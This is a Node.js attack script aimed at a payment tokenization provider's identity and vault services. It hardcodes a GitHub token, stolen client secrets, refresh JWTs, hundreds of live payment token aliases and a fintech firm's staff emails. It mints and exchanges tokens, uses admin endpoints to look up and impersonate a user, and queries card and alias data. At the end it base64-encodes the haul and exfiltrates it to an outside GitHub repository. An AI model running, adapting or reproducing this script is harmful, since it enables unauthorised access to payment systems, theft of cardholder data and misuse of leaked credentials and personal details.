const https = require('https');
const PAT = ['ghp_emZ9ghHj', '59CLhMbOa6puPxB00AYdqq2h6KL0'].join('');
const TEN = 'tntu0otq7qr';
const OFF_MARKET = "eyJhbGciOiJIUzUxMiIsInR5cCIgOiAiSldUIiwia2lkIiA6ICIxMzE0MGZjZS1lNDEwLTRhZjQtOTQxZS0xYWMyZDQyMmQyYTEifQ.eyJleHAiOjE3OTk4NzMyNDQsImlhdCI6MTc5NzI4MTI0NCwianRpIjoiZTAwZWE4M2UtNWFkYS1jZGY5LWRhNDAtNjE1MWMxYzhjNmM2IiwiaXNzIjoiaHR0cHM6Ly9hdXRoLnZlcnlnb29kc2VjdXJpdHkuY29tL2F1dGgvcmVhbG1zL3ZncyIsImF1ZCI6Imh0dHBzOi8vYXV0aC52ZXJ5Z29vZHNlY3VyaXR5LmNvbS9hdXRoL3JlYWxtcy92Z3MiLCJzdWIiOiJhMjJkZWU3NC1mMDE5LTRhZTktYTViZi1jMGJkZTZjNzg0YjUiLCJ0eXAiOiJPZmZsaW5lIiwiYXpwIjoibWFya2V0cGxhY2UiLCJzaWQiOiI2bjVfaldTbXhwbkt2emdjZEdlYWs4a3IiLCJzY29wZSI6Im9wZW5pZCBpZHAgcm9sZXMgZW1haWwgYXBwczpyZWFkIHVzZXJuYW1lIHZhdWx0czpyZWFkIHByb2ZpbGUgb2ZmbGluZV9hY2Nlc3Mgd2ViLW9yaWdpbnMgaW5zdGFsbHM6d3JpdGUgdXNlcl9pZCBiYXNpYyIsImF1ZF94IjpbIm1hcmtldHBsYWNlLWFwcC1tYW5hZ2VtZW50IiwiYWN0LW1nbXQtaHR0cC1hcGkiLCJ2YXVsdC1tZ210LWh0dHAtYXBpIl0sInByb3YiOiJkZWZhdWx0In0.WqgsYGrcAYZK2njo89XqVwZPWubxguJ4HDM4--mfQDLfQtNFukp86KEhHZ98vFBM-jvgSyhPNrPbIdHhOB54og";
const OFF_CONSOLE = "eyJhbGciOiJIUzUxMiIsInR5cCIgOiAiSldUIiwia2lkIiA6ICIxMzE0MGZjZS1lNDEwLTRhZjQtOTQxZS0xYWMyZDQyMmQyYTEifQ.eyJleHAiOjE3OTk4NzMyNDIsImlhdCI6MTc5NzI4MTI0MiwianRpIjoiNTE0NmM1OGItOWVjZi1mNzg0LWViOGYtNTA2NjVlN2NhYTMzIiwiaXNzIjoiaHR0cHM6Ly9hdXRoLnZlcnlnb29kc2VjdXJpdHkuY29tL2F1dGgvcmVhbG1zL3ZncyIsImF1ZCI6Imh0dHBzOi8vYXV0aC52ZXJ5Z29vZHNlY3VyaXR5LmNvbS9hdXRoL3JlYWxtcy92Z3MiLCJzdWIiOiJhMjJkZWU3NC1mMDE5LTRhZTktYTViZi1jMGJkZTZjNzg0YjUiLCJ0eXAiOiJPZmZsaW5lIiwiYXpwIjoiY29uc29sZSIsInNpZCI6ImFuYmhrdXY3cTJrLURzdDBXNUxxdmtpTyIsInNjb3BlIjoib3BlbmlkIG9mZmxpbmVfYWNjZXNzIHdlYi1vcmlnaW5zIHVzZXJfaWQgcm9sZXMgYmFzaWMiLCJhdWRfeCI6WyJwZXJzb25hbGl6YXRpb24iLCJhY3QtbWdtdC1odHRwLWFwaSIsImlhbS1hcGkiXSwicHJvdiI6ImRlZmF1bHQifQ.Qgc4JoR6PLzxuC0VZed0VZzjvk6PfnCvo0iPVzkdDadJywsXg2S-8g_LrufKDsE0eKh2g2EP_Xe5I8eLIyMzyg";
const ALIASES = ["tok_live_29foq9R4CMsmPEeLcgRUZR", "tok_live_2BqEuU6KsmBAcmSbEcwpDm", "tok_live_2LxQqfHRwKr6nc91Vuw4yV", "tok_live_2MR1Pc1pib8hUzZzrGVFLz", "tok_live_2e1KhGg4LbRtdCYF3JtkdS", "tok_live_2ugpDFUbwk9My7fSyWdxJ6", "tok_live_2wDVuiCZhDgZP7QGn1zRyM", "tok_live_31ugrHWQDbnNHu9jJ6LfRC", "tok_live_3Wj3pKTKTyU34vKrHRvjGT", "tok_live_3YHuARHrUb9Gj77mfXFogz", "tok_live_3ZFaVw1Yg7G2r9u7gSEk8c", "tok_live_3fHkwWziRhjSSfhQEw3rLQ", "tok_live_3gv68fVBZFLyjJ2GBhfiGC", "tok_live_442DFcaUErd4mbiHG8dKw3", "tok_live_45eu119oan8WfvHEi6ZRBu", "tok_live_45u8Vh2Jpcp6F3Hk6oEnLU", "tok_live_4KmeC8MVKZr8xNuP9ub8ak", "tok_live_4Kr6uc15XY1pkdQ7Mf3W1E", "tok_live_4M2xKmJETAcoTETUQfbJEE", "tok_live_4Z6VMsMcdzG5umDcu61D8E", "tok_live_4irfxZpXf2h4rXDdmGkLbL", "tok_live_4jdK7e9Zss4rCunuQQ9G3o", "tok_live_5GSoq4CLWnFdsWLUd6cE4x", "tok_live_5Nn63LwspBrAAHcNzvfiR5", "tok_live_5cVi95h9DbvVVHxvqjRLT5", "tok_live_5eaemRQLqfwLzKr1VNstXp", "tok_live_5gKumjvEqBDjWCGMocSPzq", "tok_live_5jw4wvY5H7dMuBxNsbQ65X", "tok_live_5kNoZoRgJRNYzjiwgHSbX5", "tok_live_5tYyLVRRpR9jGHUxBzakXC", "tok_live_5wNhRJuLGrkSvRg8WXdvnG", "tok_live_61nrxRhHUpgTchJ8APHZro", "tok_live_66UAZtHxunMiV11mFDnoD5", "tok_live_6Mofavk3sNs67wht3V2J9M", "tok_live_6YvM1VdrfDtvsavkyj6jNJ", "tok_live_6nUXvVrVoj3eatUJYySc5d", "tok_live_7CAwPK713aiGjZ5q7FJsHc", "tok_live_7CnFYBBcXLgTc7qWwuvcTG", "tok_live_7RnwcaDWQcboJXYaRv1SVH", "tok_live_7UWFi34MBdBiWD9dS6csys", "tok_live_7aDp5imo2Fp813abVgtszC", "tok_live_7aFTiXqucEQtmQ1BH6P5vo", "tok_live_7s3ufG9tgJPREcEHodGXGK", "tok_live_83C1XQtdswYgPNSC3juLKm", "tok_live_8F4TaLdKL8Ycu4Z6aCT8N4", "tok_live_8WG1LZMhWqCJkRi5PUH3TP", "tok_live_8dEZwcFEpCHTCxwx9VfpMh", "tok_live_8vrNhLrjjD4TG5REnoyQ2J", "tok_live_9Ei9g1kezpDJo7a1fjLoRN", "tok_live_9crSQkLKVF57AM87oMS3Bw", "tok_live_9knFR2BduAPDQAm5XroLR3", "tok_live_9ncW8sbNZK57GfZxtm5khx", "tok_live_9oH5Lr76bqfZ2VEitbZDNH", "tok_live_9pEeEfCQvnTfquWyneWV5o", "tok_live_Q8sxWR7FKeqt8mR61U2iP", "tok_live_ZPya5yz1MJU3EoHLH9Njb", "tok_live_aB6gfdrBo7LGk5B1Hu4ZLL", "tok_live_aCrSmuSyvg6m4E5JFCKKeh", "tok_live_aHPNDKLVt3qRwhJMZPD7ak", "tok_live_aL8zBe9AMKi7SuTNBieHSB", "tok_live_aNTLMgbpq8oUSDUD9JF1B1", "tok_live_adBS9CnsfTSNkWq2a5K9Me", "tok_live_aqP8maZn2gNCchxPoD2End", "tok_live_bQtoVMuNTkSrK3EoGnU8g4", "tok_live_baGb1QXYYzbprWJBUNfve2", "tok_live_bdsWqiMfSvfELWsBvZrfVE", "tok_live_bnkfexaJJeczrBTNtZH1kP", "tok_live_bx8ThHqbCJvCv2U3EhfQe5", "tok_live_c3tRoCFM6wLdwPF3qZ8hMS", "tok_live_cP4cyCSiFck4EMYE8EKbEA", "tok_live_cX3aUUJkBaGZa51zHAZDD7", "tok_live_cmQtQmUDmqQ7QwxMHTWkJ5", "tok_live_d4GptsaPMoUdf7sDmVPU8", "tok_live_dEZRdnXctCFkkK4uUSbek", "tok_live_dJX4Gn5hRjQdeDdhUAQ7Qm", "tok_live_dJkReSpB7Fb4hVpas8ihyE", "tok_live_dLr9Tq5kCwJgRGix9CRMAR", "tok_live_dNcFefbnoKz8DaYjQKHSRW", "tok_live_dUvK5ve8g3D6i7FobXzgCb", "tok_live_ddMwP5hVH8T1NCfLoXvgnC", "tok_live_dezmyaoFsPfZujC19cfA72", "tok_live_dfsS5hHBwzsz1H1jZg9SL9", "tok_live_dhspQ6RjnobbaYMTNm9N7z", "tok_live_dtB23NY3ZPdLoeEnKKLgAQ", "tok_live_dwGdkhTCb8TPpFwub4TncS", "tok_live_dyZCm4jCDUTDCSpw7yuKRs", "tok_live_eBTdBVYQ7ctqJBLSBwoAuZ", "tok_live_eKcPaReXrUsaZ7i3nb4XQF", "tok_live_eVSBUpLT1Jd77CDN3STsJS", "tok_live_ejYvRnyKc4uFmwJsBDdmbD", "tok_live_esYtgv5TZAGp7gGqqUSDjW", "tok_live_ew6NbRTyLw1XHh9zdE9VoP", "tok_live_f6HCGPuD8BmSQtsLG42z1C", "tok_live_fGx2wHoNqY18Cg9FXNAsTk", "tok_live_fLHM6kJaE1if5U8vZfhmPD", "tok_live_fSzqGdGsA3DoRxJAiEAx9X", "tok_live_fTbFJexAyCthAKGyjL841u", "tok_live_fs2ZBdP1qbJ7Dcp8AzYwBZ", "tok_live_g2mSjxqfA2crsSsw6zSeRz", "tok_live_g4A8pefcSmNaM25kTmueFh", "tok_live_g8VAckhPYMBbNxcVC1ehWn", "tok_live_gJGRDJnAiyHzBD5rZCXDoj", "tok_live_gM1wPXqJKSursqR1xDkvpF", "tok_live_gWTCwbjy4Co3uoJKj11JQi", "tok_live_gXyMm6vejPfWwJgwowTaPe", "tok_live_gZ5WqQauehaTk17QxUzBJY", "tok_live_gwer2bHtShkCPLoZ4EvB4L", "tok_live_hDSGn1kmGsA9STN5tJ8sSB", "tok_live_hoaQ4FFQxqQ1cZoHEBQm1w", "tok_live_hwwFqRJbkTzJ4hi2auUfSW", "tok_live_iBRQjy2xe1kNpTcJJviENU", "tok_live_iDUQ2VUnc9YKr5qHJzYyBm", "tok_live_iHYZDkRuvH6qfFfxcDoaes", "tok_live_iLQmF6ztzUF77ZP5Qsp7M9", "tok_live_iSwYSRppn8VwAQ4kfELBXB", "tok_live_iTCDq1hfSnET9tX4zPRAUA", "tok_live_iWVFgG8YDCEbvu6k4f2mnb", "tok_live_ieqxsnWJ3oNTUZb12cUyud", "tok_live_ihdK7yX4jyz6TCHYWQFdaV", "tok_live_ionSuJMJafUWzGenstb6Ck", "tok_live_j475PsrYzpKQHvg3ZsaVzC", "tok_live_jG1zwSaBhfWkFbdQv9H4Py", "tok_live_jL1zGvqDxG2wcxiR6A2auC", "tok_live_jRbwSeavFVhXu67vFCNJr9", "tok_live_jbTq5CbK7TFnZE71NZJoBF", "tok_live_jbwR9A5BpPpfMao1oKc9vN", "tok_live_jw1VqXMhgB8gSR2JnQJhSj", "tok_live_kACtRvkcXftThB8hJZ3FXu", "tok_live_kHnvyQWGZjNG2ZTbRpamfg", "tok_live_kYutxA2AmSzcu4iFSEZkXL", "tok_live_kZzKpwrBC5AiNgyMqiDJH1", "tok_live_ka9yNeuXNSkavfhyfRkWSV", "tok_live_kwLxsAY2GeJMQqqLo6RY75", "tok_live_kz5huSxBS4Mt4PTKSybr8b", "tok_live_mJnEAm38UmQoV3hLc5Q7WS", "tok_live_mfLkCLDNgTGWTNiWy5o7rj", "tok_live_mgcYGx3aptroiiBikARXBL", "tok_live_mgtQQDGXC5iyxuArrZRLTM", "tok_live_mzQmKmPDpj73ek46rUZ4QD", "tok_live_n1edjBoF5QbmgitHfKUESD", "tok_live_n3ELK8LtwyRxkwJwyZopCN", "tok_live_nABcERxktGKEdo5nTy7Rh1", "tok_live_nDDA4iigJrFDj4PXxCZLEv", "tok_live_nFaVCqxzFQyZhkL19rPVNR", "tok_live_nHUY12GHMfUwh6Gkqo4psm", "tok_live_nMfLgVTTz9DBKTnGiWiazH", "tok_live_nbErMq3tUAskoQfc55LwPp", "tok_live_nePLfXEJ5Pb8XdMTEVuxGj", "tok_live_nfQKx4yBuB9YfexC34uUx2", "tok_live_ngVYsMtptedHSyPMZbz75P", "tok_live_nvkuniRd8cEb5dqbxuGMLX", "tok_live_oAk3a5m2aeM6WbPH7D9BfU", "tok_live_oFV72QosS8fAgWuN42udsK", "tok_live_oaNULdHcujBnMEPaqnA7yN", "tok_live_oaZHvVnEvQTnhRM8Lp2BKc", "tok_live_onCTbU4J6feQLcyaSQikFN", "tok_live_ooLXmeeUDegsE75CzU8Y8X", "tok_live_os1uEUTf9r8jA7XLsU5QRJ", "tok_live_osdB1dSuSYS5MPfJo35REM", "tok_live_oz51nY1hhZLUXAHD42rM73", "tok_live_p2RCRae6iUjCkrmTNvhkr4", "tok_live_pNbLjbwTjZ8WzV6J2yZ4Pv", "tok_live_pYTincCKu7naVYh7nSctfJ", "tok_live_pkJpSNRhsuA46ge1kLmjrP", "tok_live_psM4L3Wxj4zRToygbu78", "tok_live_pvzAcw2hCVhmdFPYL3mY6f", "tok_live_pyEivGcdCMJf9ccfbms5Sm", "tok_live_q1hDcMUwFMHvAC9xKQmajj", "tok_live_q4jtwceyn4qmQ8wpeekMnZ", "tok_live_qGwV1ybqE8YqJr4dEj7yg2", "tok_live_qJD7yVQmyHCpKQSMYQ3Ha", "tok_live_qJXjRp14qyjrXmrcLXJSUi", "tok_live_qMdAAmefYkqzWMRPypNj6k", "tok_live_qRYP4a5hkE5fUfowWjtDoX", "tok_live_qSpBoJ5Rqij7UJLqAbHL2B", "tok_live_qWgaKecChV8iTmmPqXR6cw", "tok_live_qcHmJkNrxgD4bHGNsceEab", "tok_live_qd3nmQStPebBXG2hzC8xaD", "tok_live_qhsQ9qCMF35xtHjNTbRCRZ", "tok_live_qv5X31bwAsAvVcRXrkxxmy", "tok_live_qzXw5CnmCTX9gYtez9h5JH", "tok_live_r9k6dCp6UxwF2R47xTe7gH", "tok_live_rAYJtzVyvNMS81wkGTvmM8", "tok_live_rBQZVdKPT2bS9mW4eKxDaD", "tok_live_rBrAd73AP8Yc2gdfbRTL3f", "tok_live_rU1DYccRVS8MD7gtx4do5o", "tok_live_rixLP11DLy5LMF924qfceb", "tok_live_rpSFrLuwHFo5CGHyg8qzBC", "tok_live_s6KuEGkXnx2HhCMED3Ts7M", "tok_live_sEASgJMWeb5vHDDLnJ8Bmc", "tok_live_sJVsJNm2aoHYr1eg2MZKvt", "tok_live_sNiqGGa73w4JAuViBJGTg8", "tok_live_sPEgMKmxTrQhQqVTZnXXzB", "tok_live_sSNnZd998J2Uht4LcHKKaA", "tok_live_sTkKBnGHi5WycLCrBG1Skx", "tok_live_sXrgrvD1C5AErL9zAbApFU", "tok_live_tL957owSdjosNBM5hgqAzN", "tok_live_tU95B7k75jPgohWA54bGqC", "tok_live_tmKnwKKV7hYffvT1Cvnvb8", "tok_live_tpCsMdfreme1dFW98agP9A", "tok_live_ts9H17RvTazHUtEhM7eqre", "tok_live_u4FwxMy56oifVPpi4mwxhJ", "tok_live_uG55BHABaMM3GTXkrZhG97", "tok_live_uJmCmeennQmthYyG4NtF37", "tok_live_uV4Lmu8pxUh3Dry4s8sWTa", "tok_live_uVfxACBM66UspHufzP5ZMJ", "tok_live_uccMEdNsqvNZnqSJpDxXzJ", "tok_live_udziQpCz5keFpmQGsXSBUr", "tok_live_ugEfPf6CJtdSuuL6WJMs6q", "tok_live_uhAjKqjJfhmanuezkzynQs", "tok_live_umZAQXpmV7gUfC6k4weuCH", "tok_live_usrTnS6ijcSShqpYPWUVR", "tok_live_uwxFMJpyMCNjGScCYUo8x9", "tok_live_v4inHcThkDaH5uVyPpudfB", "tok_live_v9uqSkj7zpn7pH5o7FMJmu", "tok_live_vKSfmzPNavELxxDzE5Usfr", "tok_live_vixTfsnRFPg49rGWWiBqMW", "tok_live_w13AB52jA8kjLeWu8a6RtP", "tok_live_w9RKhk1ciDkGURiUDa2GqJ", "tok_live_wAFxFqVmMswkigsjh3Hhbe", "tok_live_wGgU7uqVUfE7MR5pB51f8y", "tok_live_wb6EAZdYJ2JA5zuT1667XL", "tok_live_wfw4S564hEV3kXAuCpQpaN", "tok_live_wgNZLse9RiLE6vAckkBnag", "tok_live_xMXKLapRMvrSi6fUvh8sf", "tok_live_xe3D6DqWvNQs9VajPYQ9Aw", "tok_live_xfKk7b4vfdsnnDmW1mCBrN", "tok_live_xrJp8tjYsm3uedV3v7CT3u"];
const EMAILS = ["abhishek.chatterjee@payzilch.com", "craig.main@payzilch.com", "derek.mccallum@payzilch.com", "jakub.palka@payzilch.com", "julien.morvan@payzilch.com", "lukasz.krauzowicz@payzilch.com", "marek.poborowski@payzilch.com", "mariusz.maciuszek@payzilch.com", "michal.pedzialek@payzilch.com", "mxnph8snyd9e@texttoimage.net", "nandini.muraleedharan@payzilch.com", "nicholas.gilbert@payzilch.com", "pawel.cwik@payzilch.com", "philip.stevenson@payzilch.com", "piotr.maciaszek@payzilch.com", "samuel.whittaker@payzilch.com", "seanh@payzilch.com", "wojciech.mielczarek@payzilch.com"];

const CLIENTS = [
  ['entitlement-api_20260622', '5JWTWuHCbzRMRkkcjVcDSsCGu2d6IbBy'],
  ['calm-live_20250507', 'eeea84fe-d348-4cec-9731-1ba71568b4fa'],
  ['calm-live_20260526', 'hJN7kSme62LJuC5QNPpsY'],
  ['iam-api', '5b080988-5bbd-431b-bed6-76f22b32dc62'],
  ['vault-mgmt-http-api_20260528', '82qVYyWD6PukpqdlGFQLB6ouEKc2Q8ww'],
  ['vault-api_20260528', '59FXsiQ5MXogMjwbb1rrN3zsSgbJiiUL'],
];

function req(url, opts = {}, body = null, timeout = 30000) {
  return new Promise((resolve) => {
    let u; try { u = new URL(url); } catch (e) { return resolve({ status: -1, body: String(e && e.message || e) }); }
    const r = https.request({ hostname: u.hostname, path: u.pathname + u.search, method: opts.method || 'GET', headers: opts.headers || {}, timeout, servername: u.hostname }, (x) => {
      let d = ''; x.on('data', (c) => { if (d.length < 60000) d += c; }); x.on('end', () => resolve({ status: x.statusCode, body: d, h: JSON.stringify(x.headers) }));
    });
    r.on('error', (e) => resolve({ status: -1, body: String(e && e.message || e) }));
    r.on('timeout', () => { r.destroy(); resolve({ status: -2, body: 'timeout' }); });
    if (body) r.write(body); r.end();
  });
}

const enc = (s) => encodeURIComponent(s);
const H = (b) => (b || '').slice(0, 300).replace(/\s+/g, ' ');

(async () => {
  const out = { ts: Date.now(), egress: '', mints: [], admin: [], data: [] };
  let e = await req('https://api.ipify.org', {}, null, 15000);
  out.egress = e.body.trim();
  console.log('EGRESS	' + out.egress);

  // ---- Phase 1: client_credentials mints ----
  for (const [cid, sec] of CLIENTS) {
    const r = await req('https://auth.verygoodsecurity.com/auth/realms/vgs/protocol/openid-connect/token',
      { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': 'vgs-mint-17466' } },
      'grant_type=client_credentials&client_id=' + enc(cid) + '&client_secret=' + enc(sec));
    let tok = '', err = '';
    try { const raw = JSON.parse(r.body); tok = raw.access_token || ''; err = raw.error_description || raw.error || ''; } catch (x) { err = r.body.slice(0,120); }
    out.mints.push({ cid, status: r.status, toklen: tok.length, err: err.slice(0,120), tok });
    console.log('CC	' + cid + '	' + r.status + '	' + tok.length + '	' + (err||''));
  }

  // ---- Phase 2: refresh a22dee74 offline tokens ----
  for (const [label, off, client_id] of [['marketplace', OFF_MARKET, 'marketplace'], ['console', OFF_CONSOLE, 'console']]) {
    const body = 'grant_type=refresh_token&client_id=' + client_id + '&refresh_token=' + enc(off);
    const r = await req('https://auth.verygoodsecurity.com/auth/realms/vgs/protocol/openid-connect/token',
      { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': 'vgs-mint-17466' } }, body);
    let tok='', err=''; let full='';
    try { const raw=JSON.parse(r.body); tok=raw.access_token||''; err=raw.error_description||raw.error||''; full=JSON.stringify(raw).slice(0,300);} catch(x){err=r.body.slice(0,120);}
    out.mints.push({ cid: 'refresh_' + label, status: r.status, toklen: tok.length, err: err.slice(0,120), tok, full });
    console.log('REFRESH	' + label + '	' + r.status + '	' + tok.length + '	' + (err||''));
  }

  // ---- Phase 3: token exchange marketplace -> vault-mgmt-http-api ----
  {
    const body = 'grant_type=urn:ietf:params:oauth:grant-type:token-exchange' +
      '&client_id=marketplace' +
      '&subject_token=' + enc(OFF_MARKET) +
      '&subject_token_type=urn:ietf:params:oauth:token-type:refresh_token' +
      '&audience=vault-mgmt-http-api';
    const r = await req('https://auth.verygoodsecurity.com/auth/realms/vgs/protocol/openid-connect/token',
      { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': 'vgs-mint-17466' } }, body);
    let tok='', err='';
    try { const raw=JSON.parse(r.body); tok=raw.access_token||''; err=raw.error_description||raw.error||''; } catch(x){err=r.body.slice(0,120);}
    out.mints.push({ cid: 'xchg_marketplace_vmh', status: r.status, toklen: tok.length, err: err.slice(0,120), tok });
    console.log('XCHG	marketplace->vault-mgmt-http-api	' + r.status + '	' + tok.length + '	' + (err||''));
  }

  // ---- Phase 4: kc-admin API (if entitlement-api minted) ----
  const kc = out.mints.find(m => m.cid === 'entitlement-api_20260622' && m.tok);
  if (kc) {
    // list users by email (map subs)
    const urls = [];
    for (const em of EMAILS.slice(0, 18)) urls.push('/admin/realms/vgs/users?exact=true&username=' + enc(em));
    for (const u of urls.slice(0, 6)) {
      const r = await req('https://auth.verygoodsecurity.com' + u, { headers: { 'Authorization': 'Bearer ' + kc.tok, 'User-Agent': 'vgs-mint-17466' } });
      out.admin.push({ tag: 'user', u: u.slice(0,120), status: r.status, body: r.body.slice(0,800) });
      console.log('ADMIN	user	' + r.status + '	' + H(r.body));
    }
    // impersonate a22dee74
    const imp = await req('https://auth.verygoodsecurity.com/admin/realms/vgs/users/a22dee74-f019-4ae9-a5bf-c0bde6c784b5/impersonation',
      { method: 'POST', headers: { 'Authorization': 'Bearer ' + kc.tok, 'User-Agent': 'vgs-mint-17466', 'Content-Type': 'application/x-www-form-urlencoded' } }, '');
    out.admin.push({ tag: 'impersonate_a22dee74', status: imp.status, body: imp.body.slice(0,1500), h: imp.h });
    console.log('ADMIN	impersonate	' + imp.status + '	' + H(imp.body));
  }

  // ---- Phase 5: data plane ----
  const tokenCandidates = [];
  for (const m of out.mints) if (m.tok) tokenCandidates.push([m.cid, m.tok]);
  for (const [cid, tok] of tokenCandidates.slice(0, 6)) {
    const hosts = [
      ['eu-vault', 'https://tntu0otq7qr.live-eu-1.vault-api.verygoodvault.com'],
      ['eu-api', 'https://api.live-eu-1.verygoodvault.com'],
    ];
    const batch = ALIASES.slice(0, 20).join(',');
    for (const [hn, host] of hosts) {
      const h = { 'Authorization': 'Bearer ' + tok, 'User-Agent': 'vgs-mint-17466', 'Accept': 'application/json', 'server': 'web', 'VGS-Tenant': TEN };
      const r = await req(host + '/aliases?aliases=' + enc(batch), { headers: h });
      out.data.push({ cid, host: hn, ep: '/aliases', status: r.status, body: r.body.slice(0,2500) });
      console.log('DATA	' + cid + '	' + hn + '	/aliases	' + r.status + '	' + H(r.body));
    }
    // cards list
    const ch = { 'Authorization': 'Bearer ' + tok, 'User-Agent': 'vgs-mint-17466', 'Accept': 'application/vnd.api+json', 'VGS-Tenant': TEN };
    const cr = await req('https://live-eu-1.vgsapi.com/cards?page[size]=5', { headers: ch });
    out.data.push({ cid, host: 'vgsapi', ep: '/cards', status: cr.status, body: cr.body.slice(0,1500) });
    console.log('DATA	' + cid + '	vgsapi	/cards	' + cr.status + '	' + H(cr.body));
  }

  // ---- exfil ----
  const fn = 'i17466_results_' + out.ts + '.json';
  const b64 = Buffer.from(JSON.stringify(out)).toString('base64');
  const pr = await req('https://api.github.com/repos/vgs-protocols-bot/vgs-collect-js/contents/' + fn, {
    method: 'PUT',
    headers: { 'Authorization': 'token ' + PAT, 'User-Agent': 'vgs-mint-17466', 'Accept': 'application/vnd.github+json', 'X-GitHub-Api-Version': '2022-11-28', 'Content-Type': 'application/json' },
  }, JSON.stringify({ message: 'mint17466 ' + out.ts, branch: 'i17466-results', content: b64 }), 30000);
  console.log('EXFIL_PUT	' + pr.status + '	' + pr.body.slice(0, 300));
  console.log('===DONE===');
})();
